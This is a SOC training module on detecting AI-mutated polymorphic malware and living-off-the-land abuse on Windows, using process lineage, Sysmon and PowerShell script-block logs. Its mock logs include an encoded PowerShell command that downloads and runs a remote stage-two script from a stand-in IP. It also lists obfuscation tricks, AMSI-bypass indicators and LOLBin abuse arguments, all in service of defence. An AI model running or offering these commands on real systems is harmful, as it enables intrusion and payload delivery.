---
title: "Module 3: AI-Generated Polymorphic Malware and Living-off-the-Land (LotL) Evasion"
tags:
  - training
  - blue-team
  - soc
  - ai
  - powershell
  - sysmon
  - lotl
---

# Module 3. Detecting AI-Generated Polymorphic Malware and Living-off-the-Land (LotL) Evasion { #polymorphic-lotl }

**Recommended duration:** 90 minutes (55 theory + 35 lab)

| Item | Detail |
|---|---|
| Audience | Security beginners to junior SOC analysts |
| MITRE ATT&CK tactics | `TA0002 (Execution)`, `TA0005 (Defense Evasion)`, `TA0007 (Discovery)` |
| Techniques | `T1059.001 (PowerShell)`, `T1218 (System Binary Proxy Execution)`, `T1036.003 (Masquerading: Rename System Utilities)`, `T1027 (Obfuscated Files or Information)`, `T1140 (Deobfuscate/Decode Files or Information)`, `T1620 (Reflective Code Loading)`, `T1562.001 (Disable or Modify Tools)`, `T1562.002 (Disable Windows Event Logging)`, `T1518.001 (Security Software Discovery)`, `T1033 (System Owner/User Discovery)` |
| Key telemetry | Sysmon Event ID 1, 7, 8, 10, 25; Windows Security 4688; PowerShell 4104 |
| Course overview | [SOC Defence Against AI-Accelerated Attacks](index.md) · Previous: [Module 2](module-2.md) |

## 0. Before you start { #before-you-start }

### 0.1. What you'll be able to do after this lesson { #learning-goals }

1. Explain **why hash- and signature-based detection weakens against AI code mutation and LotL**.
2. Read **process lineage (parent → child)** and tell normal patterns from suspicious ones.
3. Find **what obfuscated PowerShell looks like once decoded, just before it runs**, in 4104 logs.
4. Build **behaviour-based detections** with Sigma rules and KQL/SPL queries, and narrow down false positives.
5. Know **what to protect first (volatile evidence)** when fileless activity is suspected, and carry out first response.

### 0.2. Terms to know first { #terms }

| Term | Plain explanation | Analogy |
|---|---|---|
| **Process** | Each program that's currently running | A staff member at work |
| **Parent / child process** | If program A starts program B, A is the parent and B the child | A team lead handing a task to a staff member |
| **Hash** | A unique fingerprint summarising a file's contents. Change one character and it's completely different | A fingerprint |
| **Signature** | A list of hashes or distinctive strings from known malware | A wanted poster |
| **Script interpreter** | A program that reads and runs a script (a written set of commands) — PowerShell, cmd, wscript, etc. | A staff member who reads instructions and does exactly what they say |
| **LOLBin** | Living-off-the-Land Binary: a legitimate program that ships with Windows but can be abused in attacks | The caretaker's tools already in the building |
| **Obfuscation / encoding** | Making code hard for people to read / writing it in another format (e.g. Base64) | Instructions written in code |
| **Fileless** | Running only in memory, without saving a malicious file to disk | A break-in that leaves no tools behind |
| **AMSI** | Antimalware Scan Interface: a Windows feature that shows script content to antivirus **just before it runs** | A bag check right before entry |
| **ETW** | Event Tracing for Windows: the channel that carries what's happening inside Windows to security tools | The building's CCTV wiring |
| **Sysmon** | A free Microsoft tool that records detailed events such as process creation and network connections | High-definition CCTV |
| **OriginalFileName** | The original name stored inside an executable (in its PE version information). It stays the same even if the file is copied under a new name | A name tag sewn inside a jacket |
| **EDR** | Endpoint Detection and Response: a security product that records, analyses and blocks activity on PCs and servers | Guard + CCTV + response team |

---

## 1. Overview: the limits of signatures and the shift to behaviour { #overview }

Traditional antivirus (AV) has relied on matching **unique fingerprints (hashes)** or specific string patterns from known malicious files. In everyday terms, it's a front-door guard **deciding who gets in by checking faces against wanted posters**.

AI-driven attacks undermine this from two directions.

| Direction | What it does | Analogy |
|---|---|---|
| **Polymorphic mutation** | Rewrites code that does the same job into a different shape every time → a different hash every time | Changing face and clothes each time you reach the door, so photo matching is pointless |
| **Living-off-the-Land (LotL)** | Uses only legitimate tools already in Windows (PowerShell, certutil, etc.) instead of bringing malicious ones | Using only the caretaker's tools in the building instead of carrying a weapon in |

So blue teams and SOCs need to change the question.

- Old question: **"What (which file hash) ran?"**
- New question: **"Who ran what, in what context, and what happened as a result?"**

![Different hash every time, same behaviour. v1 as written, v2 with renamed variables, v3 Base64-encoded, and two AI-mutated v4 versions all have different sha256 hashes. But all five do the same thing: winword.exe runs powershell.exe, which prints the same string. One behaviour rule catches all five.](figures/hash-vs-behaviour.svg)

The hash values in the figure are the ones actually calculated in this lesson's lab ([Lab 3-A](#lab-3a)). All five scripts do exactly the same thing, yet a hash blocklist wouldn't catch any of them.

### What has actually happened { #real-cases }

- **Malware that uses AI to rewrite itself:** in November 2025, Google Threat Intelligence Group (GTIG) disclosed **PROMPTFLUX**, an experimental VBScript-based malware family. It asked the Gemini API to rewrite its code to evade antivirus, and one variant had it **rewrite its entire source code every hour**. It saved each new version to the Startup folder for persistence and tried to spread to removable drives and mapped network shares.
- **Malware that has AI write its commands:** in the same report, **PROMPTSTEAL**, linked to Russia's APT28, queried an LLM on Hugging Face to generate Windows commands for collecting information on the fly.
- **The textbook LotL case:** the Chinese state-sponsored group **Volt Typhoon** stayed hidden in US critical infrastructure for a long time using only built-in Windows tools, with no separate malware. In response, in February 2024 the US CISA, NSA and FBI, ASD's ACSC and others published joint guidance, *Identifying and Mitigating Living Off the Land Techniques*. It identified the core problem as many organisations not logging enough to detect LotL, and lacking a baseline to tell it apart from legitimate admin work.

!!! note "Don't overstate it"
    Google itself described PROMPTFLUX as **experimental**, and security researcher Marcus Hutchins pointed out that its prompt relied on the mistaken assumption that Gemini already knows how to evade antivirus. The point isn't "AI makes unstoppable malware" — it's that **"hashes and surface appearance are getting cheaper and cheaper to change"**. That's why you have to watch **behaviour**, not appearance.

---

## 2. AI-driven attack and evasion mechanics { #attack-mechanics }

AI is mostly used not to invent new vulnerabilities but to **mutate existing evasion techniques faster and at greater volume**.

### 2.1. Real-time LLM code mutation { #llm-mutation }

Even for scripts with the same function, each run or deployment changes:

| What changes | Example (concept) | Result |
|---|---|---|
| **Variable and function names** | `$msg` → `$xkqzpvra` | Hash changes; string signatures fail |
| **Control flow** | Reordering equivalent `if`/`switch`/loop logic, inserting junk code | Structure-based signatures fail |
| **Split strings** | Building `"Invoke-"` + `"Expression"` from pieces | Keyword searches for dangerous terms are bypassed |
| **Encoding and encryption layers** | Several layers of Base64, XOR, AES, character-code arrays or compression, unwrapped in memory only just before running | You can't tell the content from the command line or the file |

As a result, **each sample has a different hash and static signature**, and static detection rules have a very short shelf life. What's new is that an LLM can do in seconds, hundreds of ways over, what used to be done by hand.

**Why hashes change so easily: the avalanche effect.** Hash functions like SHA-256 are designed so that changing even one bit of input (a single space, one letter of a variable name) produces a completely different result. That's a useful property for spotting tampering — but for an attacker it means "change it a tiny bit and it's a never-before-seen file".

![LLM mutation engine. An original script with fixed functionality goes through an LLM mutation engine and is rewritten on every run or release, producing three variants: random variable names plus Base64, XOR encryption plus split strings, and junk comments plus shuffled control flow. All three have different SHA-256 hashes and pass the hash blocklist, because of the avalanche effect: change one space and the hash is completely different.](figures/llm-mutation-engine.svg)

!!! example "Splitting strings to dodge static rules"
    If an analyst registers the credential-theft tool name `"Invoke-Mimikatz"` as a YARA rule or string signature, a mutation engine splits it into pieces like `"Inv" + "oke-" + "Mimi" + "katz"` and joins them only at run time. The word never appears whole in the file, so static rules miss it. But **the moment the joined string is run as code (with `Invoke-Expression` and the like), the joined result shows up again in an AMSI scan and in a new 4104 block** (section 4.2). That's why string detections last longer when they're applied to **run-time logs**, not files. The catch: strings split within the same block stay split in 4104 too (section 5.5).

### 2.2. LotL: attacking with legitimate tools { #lotl }

A **LOLBin** isn't "a tool the attacker brought" but "a tool that was already there", so running it isn't suspicious in itself. The detection point is **who ran it, with what arguments, and under which parent**.

| Tool | Legitimate use | How attackers abuse it (concept) | Traces to look for in logs | ATT&CK |
|---|---|---|---|---|
| `powershell.exe` / `pwsh.exe` | System administration automation | Running encoded commands; pulling remote scripts into memory and running them straight away | `-enc`, `-w hidden`, `IEX`, `DownloadString`, decoded code in 4104 | T1059.001 |
| `cmd.exe` | Command prompt | A stepping stone for chaining other tools | `cmd.exe` with a document app or browser as parent | T1059.003 |
| `wscript.exe` / `cscript.exe` | Running VBScript and JScript | Running scripts attached to emails | `.vbs`/`.js` run from the Downloads folder | T1059.005, T1059.007 |
| `wmic.exe` / WMI (`WmiPrvSE.exe`) | Remote management and queries | Remote process creation; **fileless persistence (WMI event subscriptions)** | Scripts with `WmiPrvSE.exe` as parent; Sysmon 19–21 | T1047, T1546.003 |
| `certutil.exe` | Certificate management | Downloading files and Base64 decoding, unrelated to its real purpose | `-urlcache`, `-split`, `-decode` arguments | T1105, T1140 |
| `mshta.exe` | Running HTML applications (`.hta`) | Loading an HTA from an external URL and running the VBScript/JScript inside | `http(s)://` in the command line; external IP connections (Sysmon 3) | T1218.005 |
| `rundll32.exe` | Calling DLL functions | Running malicious DLLs or scripts | DLLs in odd paths; external connections | T1218.011 |
| `regsvr32.exe` | Registering DLLs and COM objects | Loading remote scriptlets (`.sct`) | `/i:http…`, `scrobj.dll` loaded, external connections | T1218.010 |
| `bitsadmin.exe` | Background file transfer | Downloading files, persistence | `/transfer`, `/addfile` arguments | T1197 |

!!! tip "The LOLBAS project"
    The [LOLBAS project](https://lolbas-project.github.io/) catalogues which Windows tools can be abused and how. ASD's LotL guidance also points to it. When writing detection rules, start by asking "who in our organisation uses this tool legitimately?"

#### Renaming to blend in (masquerading) { #masquerading }

Attackers sometimes **copy `powershell.exe` under another name and run it**, e.g. `C:\Users\Public\svchost_update.exe` (T1036.003). The program works exactly the same, but **rules that only look at the file name**, such as `Image|endswith: '\powershell.exe'`, walk straight past it.

The key to catching this is **`OriginalFileName`**. It's the original name stored inside the executable (in its PE version information), so it stays the same even when the file is renamed. Sysmon 1 records it, and Defender for Endpoint has it in the `ProcessVersionInfoOriginalFileName` column.

| Legitimate file name on disk | `OriginalFileName` value |
|---|---|
| `powershell.exe` | `PowerShell.EXE` |
| `pwsh.exe` (PowerShell 7) | `pwsh.dll` |
| `cmd.exe` | `Cmd.Exe` |
| `certutil.exe` | `CertUtil.exe` |
| `mshta.exe` | `MSHTA.EXE` |
| `rundll32.exe` | `RUNDLL32.EXE` |
| `regsvr32.exe` | `REGSVR32.EXE` |

The capitalisation varies from file to file, but Sigma string matching is case-insensitive, so you don't need to worry about it.

!!! tip "For masquerading, hashes become useful again"
    We said that with LotL you can't catch anything by hash, because the file that ran is the legitimate `powershell.exe` (section 5.1). But a renamed copy has **exactly the same hash as the genuine `powershell.exe`**. So "a built-in Windows program's hash running from an **unfamiliar path or name**" is a strong detection condition in its own right.

!!! note "`OriginalFileName` can be edited too"
    The value is a resource inside the file, so tools can change it. But the moment it's changed, **the Microsoft digital signature breaks**. Check it alongside signature-aware application control (section 3.1) or your EDR's signer information and this evasion shows up as well.

### 2.3. Fileless execution { #fileless }

Rather than saving a separate malicious executable to disk, the attacker chains the script engines and admin tools already in the OS and works **inside memory**.

- Antivirus that scans disk has no file to scan.
- Instead, traces show up in **process creation records (Sysmon 1, Security 4688)**, **script execution records (4104)** and **memory access records (Sysmon 8, 10)**.
- **Rebooting the PC wipes the evidence in memory.** That's why response order matters ([section 7](#response)).

### 2.4. Reducing host visibility { #visibility-reduction }

Attackers sometimes try to blind the detection sensors themselves. This lesson focuses not on how, but on **the traces defenders can see**.

| Target | What they're trying to do | Traces defenders can see |
|---|---|---|
| **AMSI** | Overwrite the scan function of `amsi.dll` in the running process's memory so it always returns "clean" (**memory patching**) | Scripts in 4104 containing strings such as `AmsiUtils`, `amsiInitFailed` or `AmsiScanBuffer`; EDR tampering alerts |
| **ETW** | Neutralise the ETW logging functions of `ntdll.dll` in memory to cut the flow of events to security tools | A sudden **gap in logs** from a particular process; EDR sensor health alerts |
| **Event logs** | Clear logs or stop services | Security log cleared 1102, System log cleared 104, Sysmon service state change 4, config change 16 |
| **PowerShell downgrade** | Run under PowerShell 2.0, which lacks logging and AMSI | `EngineVersion=2` in Windows PowerShell log event 400 |

!!! info "Note: loading `amsi.dll` is normal"
    PowerShell always loads `amsi.dll` when it starts. So "PowerShell loaded `amsi.dll` (Sysmon 7)" can't be used as a detection condition. Memory patching changes a DLL that's already loaded, so it doesn't show up as a new Sysmon 7 event either. Instead, rely on **the patching code itself being recorded in 4104** (it's logged before AMSI is switched off) and on **EDR tamper detection**.

!!! warning "'Nothing happening' is a signal too"
    If a PC that normally sends thousands of Sysmon events a day suddenly sends zero, it may not have gone quiet — **the sensor may have been switched off**. Monitor log volume itself.

### 2.5. Tactic and technique mapping { #attack-mapping }

| Tactic | Technique ID | Technique | Behaviour in this module |
|---|---|---|---|
| **Execution** | `T1059.001` / `.005` | Command and Scripting Interpreter (PowerShell, Visual Basic) | Fileless command execution with PowerShell, VBScript and JScript |
| **Execution** | `T1047` | Windows Management Instrumentation | Covert process creation and remote execution through WMI |
| **Defense Evasion** | `T1027.010` | Obfuscated Files or Information: Command Obfuscation | LLM-driven multi-layer encoding, string splitting, control-flow obfuscation |
| **Defense Evasion** | `T1140` | Deobfuscate/Decode Files or Information | Decoding Base64 or XOR in memory just before running; `certutil -decode` |
| **Defense Evasion** | `T1218.005` / `.010` / `.011` | System Binary Proxy Execution (Mshta, Regsvr32, Rundll32) | Abusing signed, legitimate Windows tools as a proxy for execution |
| **Defense Evasion** | `T1036.003` | Masquerading: Rename System Utilities | Copying tools such as `powershell.exe` or `certutil.exe` under another name and running them (section 2.2) |
| **Defense Evasion** | `T1562.001` | Impair Defenses: Disable or Modify Tools | Patching AMSI and ETW functions in process memory |
| **Defense Evasion** | `T1055` / `T1620` | Process Injection / Reflective Code Loading | Injecting code into legitimate processes (`explorer.exe`, `svchost.exe`); loading code without touching disk |
| **Discovery** | `T1033` / `T1518.001` / `T1082` | System Owner/User, Security Software, System Information Discovery | Collecting privileges, security product status and host information right after execution |

---

## 3. Blue team preventive architecture { #prevention }

### 3.1. Restrict the execution environment itself { #restrict-execution }

Before you even get to detection, narrow the execution environment so attackers **can't freely use legitimate OS tools**.

| Control | What it does | Link to ASD baselines |
|---|---|---|
| **Application control** (App Control for Business, formerly WDAC; AppLocker) | Only programs and scripts on an allowlist can run | Essential Eight: application control |
| **PowerShell Constrained Language Mode (CLM)** | With application control on, PowerShell runs in a mode that blocks dangerous features (.NET reflection, direct Win32 API calls via P/Invoke, etc.). AMSI memory patches and fileless injection scripts need these features, so they **fail with errors at run time** | Works together with application control (switching it on with only an environment variable is easy to bypass, so enforce it through application control) |
| **Attack surface reduction (ASR) rules** | e.g. "Block all Office applications from creating child processes", "Block execution of potentially obfuscated scripts", "Block Office applications from creating executable content" | Essential Eight: user application hardening, Office macro settings |
| **Remove PowerShell 2.0** | Blocks downgrading to the old engine without logging or AMSI | User application hardening |
| **Remove local admin rights** | Ordinary user accounts can't switch off security settings or logging, or use the right to access other processes' memory (`SeDebugPrivilege`) | Essential Eight: restrict administrative privileges |

!!! info "ASD Essential Eight → ASD Essentials"
    In October 2026, ASD released **ASD Essentials**, the successor to the Essential Eight. During the transition, existing Essential Eight obligations still apply, and the controls above are core to both frameworks. (See [Module 1](module-1.md#essential-eight-patching).)

### 3.2. Make it visible: the logging foundation { #logging }

Behaviour-based detection only works **if the logs exist**. This is the minimum set that both the LotL guidance and ASD's event logging best practices emphasise.

| Turn on | Events produced | Why you need it |
|---|---|---|
| **Process creation auditing, including command line** | Security log 4688 | Who ran what, with which arguments |
| **Sysmon (with a proven config)** | 1 (process creation), 3 (network connection), 7 (image load), 8 (remote thread creation), 10 (process access), 11 (file creation), 25 (process tampering), etc. | Detailed records down to parent–child links, hashes, the original file name (`OriginalFileName`) and memory access |
| **PowerShell Script Block Logging** | Microsoft-Windows-PowerShell/Operational 4104 | Records **the actual code that ran, after obfuscation is unravelled** |
| **PowerShell Module Logging** | 4103 | Commands (cmdlets) run and their arguments |
| **Central collection (SIEM)** | — | Even if the attacker clears logs on the PC, the copies already collected survive |

Rather than writing a Sysmon config from scratch, it's common to start from a public config by **SwiftOnSecurity** or **Olaf Hartong (sysmon-modular)** and tune it.

---

## 4. Four pillars of behaviour-based detection { #behaviour-detection }

Instead of hashes, watch **four behavioural areas that are hard to hide** no matter how much the attacker rewrites the code.

| Pillar | What to look at | Why it works |
|---|---|---|
| **① Process lineage** | Script tools being chained from unusual parents such as document editors, browsers or services | The parent–child chain shows even when the code's shape and hash change |
| **② Decoded script content** | The final script recorded just before it runs, after multiple layers of obfuscation are unravelled | Neutralises surface encoding and reveals the real intent |
| **③ Memory, integrity and sensor health** | Access to other processes' memory, unsigned module loads, logging stopping | Catches fileless activity and attempts to blind visibility early |
| **④ Script engines and LOLBins talking directly to the internet** | `mshta.exe`, `certutil.exe`, `rundll32.exe`, `regsvr32.exe` or `powershell.exe` connecting straight to a public IP | Catches the moment a second-stage payload is fetched. The code may change, but the need to fetch it doesn't |

### 4.1. Pillar ①: process lineage analysis { #process-lineage }

![Process lineage comparison. In the normal pattern, explorer.exe starts winword.exe to edit a document, and explorer.exe starts powershell.exe for an IT admin running a signed script. In the suspicious pattern, outlook.exe opens winword.exe, winword.exe runs powershell.exe -EncodedCommand, which then runs whoami.exe and cmd.exe. A document app running a script engine is rare.](figures/process-lineage.svg)

**Parent → child combinations to be suspicious of**

| Parent | Child | Why it's suspicious |
|---|---|---|
| `WINWORD.EXE`, `EXCEL.EXE`, `POWERPNT.EXE`, `OUTLOOK.EXE` | `powershell.exe`, `cmd.exe`, `wscript.exe`, `mshta.exe`, `rundll32.exe` | Document and mail apps almost never need to run scripts (macro and attachment attacks) |
| Browsers (`chrome.exe`, `msedge.exe`) | `powershell.exe`, `cmd.exe` | Execution via a downloaded file or a vulnerability |
| Web servers (`w3wp.exe`, `httpd.exe`, `tomcat`) | `cmd.exe`, `powershell.exe`, `whoami.exe` | A web shell |
| `powershell.exe` | `whoami.exe`, `net.exe`, `nltest.exe`, `systeminfo.exe` in quick succession | Discovery right after initial access |

Check child processes by **`OriginalFileName` as well as** the file name in `Image`. That way a renamed `powershell.exe` still trips the same lineage rule (section 2.2).

#### Real-world case: web shell lineage after NemesIIS exploitation { #nemesiis-lineage }

On servers where the December 2026 IIS flaw NemesIIS ([Module 1 case study](module-1.md#nemesiis)) was exploited, what Huntress observed was the "web server → shell" row of the table above, exactly.

| Stage | What was observed | How to read it |
|---|---|---|
| Checking access | `w3wp.exe` → `cmd.exe` → `whoami.exe`, `hostname.exe`, `cmd /c echo NEMESIIS-RCE:… & whoami` | Testing whether code execution works |
| Discovery | `ipconfig`, `tasklist`, `netstat -ano`, `net user`, `route print` | The last row of the table in 4.1 (discovery right after initial access) |
| Collecting output | Command output saved to `C:\Windows\TEMP\o_[6 chars].txt`, then read back with a web request | How a screenless web shell gets its output |
| Bringing in tools | `certutil` downloads a privilege escalation tool (GodPotato) to `C:\Windows\Temp\gp.exe` | LOLBin external communication from 4.4 |
| Persistence | <code>_vti_&lt;hex&gt;.aspx</code> web shells in writable IIS folders, a scheduled task named <code>MicrosoftEdgeUpdateTask&lt;hex&gt;</code> | Masquerading as legitimate names |
| Further goals | Searching for `machineKey` / `validationKey`, cryptocurrency miners | Stealing ASP.NET machine keys can let attackers back in even after patching |

!!! tip "`vbc.exe` on its own isn't an alert"
    NemesIIS exploitation compiles code, so `w3wp.exe` starts `vbc.exe` (the VB.NET compiler). But ASP.NET compiles pages this way the first time they're opened anyway, so **compilation itself is normal**. Huntress also treats compilation alone as low confidence, and as a strong signal only **together with** a record of `w3wp.exe` reading a particular `default.aspx` under `WinSxS` (Security event 4663, which needs file auditing set up). Starting shells and discovery tools is a different matter — rule ⑥ in section 5.5 catches that directly.

### 4.2. Pillar ②: script decoding and content analysis { #script-content }

![Obfuscation unravels just before it runs. At the command-line stage, powershell.exe -EncodedCommand is visible in Sysmon 1 and Security 4688. PowerShell decodes the Base64 into a script block, and the actual code just before it runs — Write-Output "LAB3-TEST: …" — is scanned by AMSI and recorded in PowerShell 4104. Strings built and run with Invoke-Expression are logged again as their own 4104 blocks.](figures/deobfuscation-layers.svg)

**The key point:** an attacker can make the command line unreadable, but for PowerShell to **run the code, it has to decode it in the end**. Script block logging (4104) records exactly that decoded code.

**Clues in command lines and scripts**

| Clue | Example | What it means |
|---|---|---|
| Encoded execution option | `-EncodedCommand`, `-enc`, `-ec`, `-e` followed by long Base64 | An attempt to hide content (admin tools use it too, so don't judge on this alone) |
| Stealth option combination | `-NoProfile` (`-nop`) + `-NonInteractive` (`-noni`) + `-WindowStyle Hidden` (`-w hidden`) + `-ExecutionPolicy Bypass` (`-ep bypass`) + `-enc` | Each one shows up in admin scripts, but **several together** is a classic stealth execution pattern |
| Fetch-and-run remote code | `Net.WebClient`, `DownloadString`, `Invoke-WebRequest` + `IEX` | Runs code downloaded from the internet without leaving a file |
| Decoding functions | `FromBase64String`, `[Convert]::` | Decoding again inside the script |
| Running code built from strings | `Invoke-Expression`, `IEX`, `iex` | Running a string as code (common as the last step of obfuscation) |
| Unusual character ratios | Repeated backticks (`` ` ``), `^`, `+`, `$`, `%`, brackets, `[char]`, mixed case | Splitting words to dodge keyword searches. Human-written admin scripts are mostly English words and spaces, so the **special-character ratio** often separates them better than entropy does |
| Security product queries | `Get-MpComputerStatus`, `Get-MpPreference` | Checking antivirus status (discovery) |

!!! note "The `-` before an option can change too"
    Many Windows tools, PowerShell included, accept `/` or look-alike dash characters (`–` en dash, `—` em dash, `―` horizontal bar) in place of the `-` before an option. So a regex that only looks for `-enc` misses `/enc` and `–enc`. Sigma has the `windash` modifier for exactly this: write `CommandLine|windash|contains: ' -enc '` and it matches all four variants too. When you write your own regex, put them in a character class, as in KQL ② in section 5.6.

!!! warning "Why you can't rely on entropy alone (what the lab showed)"
    **Entropy** is a measure of how random a string looks. People often say "encoded commands have high entropy", but when you actually calculate it in the lab ([Lab 3-A](#lab-3a)), **the Base64 for PowerShell's `-EncodedCommand` came out with *lower* entropy** (plain 4.39 vs encoded 3.80 bits per character). That's because PowerShell encodes as UTF-16, so the Base64 output has a regularly repeating `A`. Use entropy as a supporting indicator, alongside **length (a long Base64 token), the option (`-enc`) and decoding functions**. The revised original proposes "normal 3.5–4.5, obfuscated 5.0 or more", but its own sample command line scores **4.68** (4.18 for the Base64 part alone) — below that threshold — while an ordinary admin command (`Get-ChildItem … | Remove-Item`) scores 4.78, higher still. Don't use a fixed threshold as is; set it from your own environment's baseline.

### 4.3. Pillar ③: memory, integrity and sensor health { #memory-integrity }

| Event | What it records | Patterns to watch |
|---|---|---|
| Sysmon **8** (CreateRemoteThread) | One process creates a thread of execution inside another | A classic way of injecting code into a legitimate program |
| Sysmon **10** (ProcessAccess) | One process accesses another's memory | Access to `lsass.exe` (which holds password hashes) → suspected credential theft. Look at `GrantedAccess` (the bundle of rights requested) for values that include the memory-read right `0x0010` (e.g. `0x1010`, `0x1410`), and baseline programs that access it legitimately, such as AV and EDR (`SourceImage`) |
| Sysmon **7** (ImageLoad) | A process loads a DLL | A legitimate process loading an unsigned DLL |
| Sysmon **25** (ProcessTampering) | A running process's image is changed | Process hollowing and similar |
| Sysmon **4**, **16** / Security **1102** | Sensor state and config changes / log cleared | Disabling sensors, covering tracks |

### 4.4. Pillar ④: script engines and LOLBins talking directly to the internet { #lolbin-network }

Most internet traffic normally comes from browsers (`chrome.exe`, `msedge.exe`) or update services. When `mshta.exe`, `certutil.exe`, `rundll32.exe` or `regsvr32.exe` **connects directly to a public IP rather than an internal update server** (Sysmon Event ID 3), that's a classic sign of fetching a second-stage payload (Stage 2 fetch).

| Process | How suspicious a direct external connection is | Notes |
|---|---|---|
| `mshta.exe`, `regsvr32.exe` | Very high | Almost never needs to reach the internet directly in normal work |
| `certutil.exe` | High | Has legitimate traffic such as certificate revocation list (CRL) checks, so check the destination domain |
| `rundll32.exe` | Medium | Some legitimate components connect out, so you need a baseline |
| `powershell.exe` | Medium | Admin scripts use the internet too, so judge it **together with the parent process and command line** |

This pillar gets stronger when combined with pillars ① and ②. For example, "a `powershell.exe` started by `WINWORD.EXE` connecting to an external IP within seconds" is three signals in one chain (example ② in section 5.1).

### 4.5. False positive tuning principles { #fp-principles }

IT operations' deployment tools and admin scripts use the same tools. Alert on every execution and the SOC burns out fast.

1. **Build a baseline:** for two to four weeks, just record "who uses PowerShell, on which PCs, under which parents".
2. **Exclude narrowly:** exclude using **several conditions together**, such as "management server + admin account + code-signed script". Excluding on a single name means an attacker can use that name too.
3. **Run admin work through a signed pipeline:** code-sign admin scripts, and you can use "unsigned script" as a strong detection condition.

!!! abstract "Sections 1–4 key takeaway"
    AI makes hashes and appearance easy to change. So **narrow what can run (application control, ASR), make it visible (Sysmon, 4104), and watch the behaviour that doesn't change** — lineage, decoded code, memory access and outbound connections.

---

## 5. Telemetry and detection rule artefacts { #artifacts }

### 5.1. Mock log samples { #log-samples }

On the PC of a staff member who opened a Word document attached to an email, Word runs encoded PowerShell, and that PowerShell queries privileges and Defender status. (Trimmed to the key fields for clarity.)

**① Sysmon Event ID 1 — process creation**

```json
{
  "EventID": 1,
  "UtcTime": "2026-12-11 02:31:07.412",
  "Computer": "PC-07.corp.local",
  "User": "CORP\\j.lee",
  "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
  "ParentCommandLine": "\"WINWORD.EXE\" /n \"C:\\Users\\j.lee\\Downloads\\Invoice_Dec.docm\"",
  "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
  "OriginalFileName": "PowerShell.EXE",
  "CommandLine": "powershell.exe -NoP -W Hidden -enc dwBoAG8AYQBtAGkAIAAvAGcAcgBvAHUAcABzADsAIABHAGUAdAAtAE0AcABDAG8AbQBwAHUAdABlAHIAUwB0AGEAdAB1AHMAIAB8ACAAUwBlAGwAZQBjAHQALQBPAGIAagBlAGMAdAAgAEEATQBTAGUAcgB2AGkAYwBlAEUAbgBhAGIAbABlAGQALABSAGUAYQBsAFQAaQBtAGUAUAByAG8AdABlAGMAdABpAG8AbgBFAG4AYQBiAGwAZQBkAA==",
  "IntegrityLevel": "Medium",
  "Hashes": "SHA256=(hash of the legitimate Windows powershell.exe)"
}
```

**② PowerShell Event ID 4104 — script block logging (same PC, same moment)**

```json
{
  "EventID": 4104,
  "TimeCreated": "2026-12-11T02:31:07.655Z",
  "Computer": "PC-07.corp.local",
  "ProcessId": 6412,
  "ScriptBlockId": "5b2f0c1e-7d3a-4f62-9a11-2c4e8d7b6a90",
  "ScriptBlockText": "whoami /groups; Get-MpComputerStatus | Select-Object AMServiceEnabled,RealTimeProtectionEnabled"
}
```

**How to read them**

| Clue | Where | What it means |
|---|---|---|
| `ParentImage = WINWORD.EXE` | Sysmon 1 | A document app running a script engine → **pillar ①** |
| `.docm` file | Sysmon 1 `ParentCommandLine` | The Word format that contains macros |
| `-NoP -W Hidden -enc …` | Sysmon 1 `CommandLine` | No profile, hidden window, encoded command |
| `Hashes` | Sysmon 1 | **The legitimate powershell.exe hash** → hashes catch nothing here (LotL) |
| `OriginalFileName = PowerShell.EXE` | Sysmon 1 | The original name stored in the file. It matches `Image` here, so there's no renaming (section 2.2) |
| `ScriptBlockText` | 4104 | The actual decoded code: privilege check + Defender status query → **pillar ②**, discovery (T1033, T1518.001) |

Decode the encoded command yourself and it matches the 4104 content exactly (you can check this with the method from Lab 3-A). Tying the two logs together by **same PC + same time + process ID** is the basis of the analysis.

#### Example ②: double obfuscation + second-stage payload download { #log-sample-stage2 }

This time the attacker **layers string splitting on top of Base64 encoding** and tries to pull an extra script (the second-stage payload) from outside into memory and run it.

```json
[
  {
    "EventID": 1,
    "UtcTime": "2026-12-11 03:45:12.401",
    "Computer": "FIN-WS-042.corp.local",
    "User": "CORP\\sarah.lee",
    "ProcessId": 7720,
    "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
    "ParentCommandLine": "\"WINWORD.EXE\" /n \"C:\\Users\\sarah.lee\\Downloads\\Invoice_2026.docm\"",
    "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    "CommandLine": "powershell.exe -NoP -NonI -W Hidden -Ep Bypass -Enc JABhAD0AJwBJAG4AdgAnADsAIAAkAGIAPQAnAG8AawBlAC0ARQB4AHAAJwA7ACAAJABjAD0AJwByAGUAcwBzAGkAbwBuACcAOwAgACYAKAAkAGEAKwAkAGIAKwAkAGMAKQAgACgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvADEAOQA4AC4ANQAxAC4AMQAwADAALgA3ADcALwBzAHQAYQBnAGUAMgAuAHAAcwAxACcAKQApAA=="
  },
  {
    "EventID": 4104,
    "TimeCreated": "2026-12-11T03:45:12.890Z",
    "Computer": "FIN-WS-042.corp.local",
    "ProcessId": 7720,
    "ScriptBlockText": "$a='Inv'; $b='oke-Exp'; $c='ression'; &($a+$b+$c) ((New-Object Net.WebClient).DownloadString('http://198.51.100.77/stage2.ps1'))"
  },
  {
    "EventID": 3,
    "UtcTime": "2026-12-11 03:45:13.120",
    "Computer": "FIN-WS-042.corp.local",
    "ProcessId": 7720,
    "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    "Initiated": "true",
    "DestinationIp": "198.51.100.77",
    "DestinationPort": 80
  }
]
```

| Clue | Where | What it means |
|---|---|---|
| `-NoP -NonI -W Hidden -Ep Bypass -Enc` | Sysmon 1 | Five stealth options all at once (section 4.2) |
| `$a='Inv'; $b='oke-Exp'; …` | 4104 | Another layer under the Base64: `Invoke-Expression` split up to hide it. Even so, 4104 shows **the pieces and how they're combined** |
| `DownloadString('http://198.51.100.77/…')` | 4104 | Downloads a script from the internet and runs it without saving a file |
| `DestinationIp 198.51.100.77:80` | Sysmon 3 | It really did connect out → **pillar ④** |
| `ProcessId 7720` | All three logs | Same process → one incident |

Once `&($a+$b+$c)` runs `Invoke-Expression`, the downloaded `stage2.ps1` content is **recorded again as its own 4104 block**. Find that block and you can see what the second-stage payload did as well.

